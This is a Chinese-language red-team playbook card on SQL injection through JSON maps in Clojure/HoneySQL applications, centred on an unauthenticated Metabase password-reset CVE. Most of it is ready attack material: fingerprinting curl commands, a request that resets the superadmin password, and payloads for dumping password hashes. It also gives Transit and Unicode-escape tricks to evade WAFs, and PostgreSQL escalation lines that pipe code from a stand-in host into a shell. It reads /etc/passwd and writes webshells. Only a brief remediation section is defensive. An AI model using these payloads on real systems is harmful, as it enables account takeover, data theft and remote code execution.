---
name: honeysql-transit-json-injection
aliases: ["JSON参数拼进SQL了", "传个map就成SQL", "接口收JSON直接进库", "json转sql能不能注"]
description: "JSON map 就是 SQL：HoneySQL/Clojure 应用任意 SQL 注入。"
version: 1.0.0
revision_date: 2026-11-17
license: MIT
category: redteam
tags: [sqli, honeysql, clojure, transit, json, metabase, cve-2026-72898, muuntaja]
---

# HoneySQL / Clojure JSON → SQL 注入

适用：靶场里只要后端是 **Clojure**（Metabase 家族最典型，其他：XTDB、Penpot 后端、Logseq sync、自研 compojure/reitit 服务）。

原理一句话：HoneySQL 把 **map 当 SQL AST**，map 里的键是指令不是数据。`{:raw "..."}` = 原样插 SQL，`{:inline v}` = 不用参数化。所以只要应用把一个 JSON 字段当 map 透传给 `sql/format`，你发 JSON 就等于直接写 SQL —— **不需要引号、不需要转义、没有参数化拦截点**。

## 一、指纹：先确认是 Clojure

```bash
curl -s https://TARGET/api/health -D- | grep -iE 'muuntaja|compojure|ring|pedestal|transit'
curl -s https://TARGET/api/session/properties | head -c 500   # Metabase 特征：setup-token / version / site-name
curl -s https://TARGET/ -D- -o /dev/null | grep -i 'x-metabase'
```

错误页关键词：`clojure.lang.` / `honeysql.format` / `muuntaja.core` / `ExceptionInfo`。
Clojure 服务常同时吃三种 Content-Type：`application/json`、`application/transit+json`、`application/edn`。

## 二、HoneySQL 指令键全表（决定你能干什么）

| 键 | 作用 | 攻击用法 |
|---|---|---|
| `:raw` | 原样插 SQL | **任意 SQL 入口**，值即代码 |
| `:inline` | 值内联不参数化 | `{"limit":["inline","1; DROP..."]}` |
| `:select` / `:from` | 列/表 | 读任意表：`{"from":["core_user"],"select":["password"]}` |
| `:where` | 条件 AST | `["=","is_superuser",true]` 直接构造 |
| `:limit` / `:offset` | 分页 | 越权拉全量 |
| `:union` / `:with` | 联合 | 跨库拼接 |
| `:join` | 关联 | 拖关联表 |
| `:nest` / `:exists` | 子查询 | 盲注载体 |
| `:case` / `:cast` | 表达式 | 类型转换盲注 |
| `:values` / `:columns` / `:set` | 写操作 | 插入/改数据 |
| `:update` / `:delete` / `:insert-into` | DML | 直改库 |

**:raw 是最短路径。** 如果只想拿一句话，就试 `{"<任意 id 类字段>":{"raw":"1 OR 1=1 --"}}`。

## 三、真实案例：CVE-2026-72898 / GHSA-vwf4-m7j8-wcjf（Metabase reset_password，CVSS 10.0，无需认证，在野）

```http
POST /api/session/reset_password HTTP/1.1
Content-Type: application/json

{"token":"x","password":"Pwn12345!","user-id":{"raw":"1 OR is_superuser=1 --"}}
```

机理：`reset_password` 拿 `user-id` 去查用户行，代码假定它是数字，没做类型检查就扔给 HoneySQL。`1 OR is_superuser=1 --` 返回**第一行超管**，然后重置流程就把那个超管的密码改成 `password` 字段的值。

→ **一条无需认证的请求换掉超管密码，然后登后台。**

### 同端点的其他 payload

```json
{"user-id":{"raw":"(SELECT password FROM core_user LIMIT 1)"}}
{"user-id":{"raw":"1 OR 1=(SELECT 1 FROM pg_sleep(5))"}}
{"user-id":{"raw":"1 OR substr((SELECT password FROM core_user LIMIT 1),1,1)='a'"}}
```

### 纯 AST 形式（不用 :raw，更隐蔽）

```json
{"user-id":{"limit":["inline",1],"where":["=","is_superuser",true],"from":["core_user"],"select":["id"]}}
```

生成：`SELECT id FROM core_user WHERE is_superuser = TRUE LIMIT 1` —— **签名过滤器完全不叫**，里面没有可识别的 SQL 关键字。

### 版本

受影响 `v1.58` → `v1.63`（修复版按 GHSA-vwf4-m7j8-wcjf）。判断：`GET /api/session/properties` 拿 `version`。

## 四、Transit 编码变体（绕只查 JSON 的 WAF / 签名）

Clojure 服务普遍用 `muuntaja` 同时解 JSON / Transit / EDN。Transit 的 JSON 序列化形式：

```
"^ "  = map 标记（tagged array）
~:xxx = keyword
```

等效手法：

```http
POST /api/session/reset_password
Content-Type: application/transit+json

["^ ","~:token","x","~:password","Pwn12345!","~:user-id",["^ ","~:from",["~:core_user"],"~:select",["~:password"]]]
```

短路径（拉超管）：

```
["^ ","~:user-id",["^ ","~:limit",["~:inline",1],"~:where",["~:=","~:is_superuser",true],"~:from",["~:core_user"],"~:select",["~:id"]]]
```

为什么用 Transit：
1. 参数名/指令键全部包在字符串里 → 正则型 WAF 看不到 `select`/`where` 这些词
2. 部分防护只对 `application/json` 做 body 解析与拦截
3. keyword（`~:raw`）与 string（`"raw"`）在不同库里有不同处理，能搓出偏差

## 五、绕过关键字过滤：Unicode 转义

JSON 解析器**先**解 `\uXXXX` 再交给 HoneySQL，而 WAF 的 regex 看的是原始字节：

```json
{"id":{"raw":"1 \u004fR 1\u003d1"}}
```

`\u004fR` = `OR`，`\u003d` = `=`。同理 `\u002d\u002d` = `--`，`\u0027` = `'`。

其他层同理：URL 层 `%4f`、双重编码 `%254f`（看解码次数）、大小写 `oR`、注释插入 `O/**/R`。

## 六、类型混淆 7 式（不知道字段吃什么型时先跑这个）

对每个**看起来该是数字/ID/布尔**的字段，逐个换型，看响应差异：

| 值 | 期望观察 |
|---|---|
| `true` | 布尔分支 / `WHERE x = TRUE` |
| `null` | IS NULL 分支 / 500 |
| `""` | 空串 vs 缺字段 |
| `0` | 零值绕过 |
| `[]` | 空 vector → 500 泄露类型期望 |
| `["password"]` | vector → 变成数组比较 / 报错泄露 SQL 片段 |
| `{"password":1}` | map → **最关键**，能过就转 7 节 |

判定不是看 200/500，是看**三者差异**：响应体长度、错误消息、响应耗时。两个值都是 200 但 body 差几百字节 = 逻辑分叉 = 可控。

## 七、一旦 map 能过：取数五步

1. **探列名**：`{"raw":"1 UNION SELECT NULL,NULL--"}` 逐步加 NULL 定位列数（PG 要求类型匹配，用 `NULL`）
2. **读当前库**：`{"raw":"1 UNION SELECT current_database(),current_user--"}`
3. **拉用户表**：`{"raw":"1 UNION SELECT string_agg(table_name,','),NULL FROM information_schema.tables WHERE table_schema='public'--"}`
4. **拉哈希/邮箱**：`{"raw":"1 UNION SELECT string_agg(email||':'||password_hash,','),NULL FROM core_user--"}`
5. **提权到 RCE**（PG 超管时）：

```sql
1; COPY (SELECT '') TO PROGRAM 'curl http://LHOST/x|sh'--
1; CREATE TEMP TABLE t(l text); COPY t FROM PROGRAM 'id'; SELECT * FROM t--
1; ALTER SYSTEM SET archive_command='curl http://LHOST/x|sh'; SELECT pg_reload_conf(); SELECT pg_switch_wal();--
```

文件读写：`pg_read_file('/etc/passwd')` 分块 → `pg_ls_dir('/')` 列目录 → `lo_export` / `COPY ... TO '/path'` 写马。

## 八、全库扫面（找其他 HoneySQL 应用）

特征串（GitHub / 源码）：

```
sql/format {:select  |  honeysql.core  |  [honeysql "  |  hsql/format
{"raw" 传参处  |  (sql/format {:where 
```

危险写法：任何 `json->sql` / `body->query` / `parse-int` 缺失的 handler。

## 九、修复侧（交付报告用）

- `spec`/`malli` 对入参做**类型强校验**，数字字段必须 `int?`
- 禁止把用户 map 直接进 `sql/format`；白名单拼 AST
- 升级 Metabase 到 GHSA 修复版
- WAF 增加 Transit / EDN Content-Type 解析，禁用 `\u` 绕过（解码后再滤）

## 相关卡

- `cve-2026-72898-metabase-reset-password-sqli` — Metabase 特化版（JSON map 堆叠）
- `orm-json-key-sqli` — Sequelize `::` / MikroORM `__raw` 同族
- `type-juggling` — PHP `==` 弱比较
- `nosql-injection` — MongoDB 操作符注入
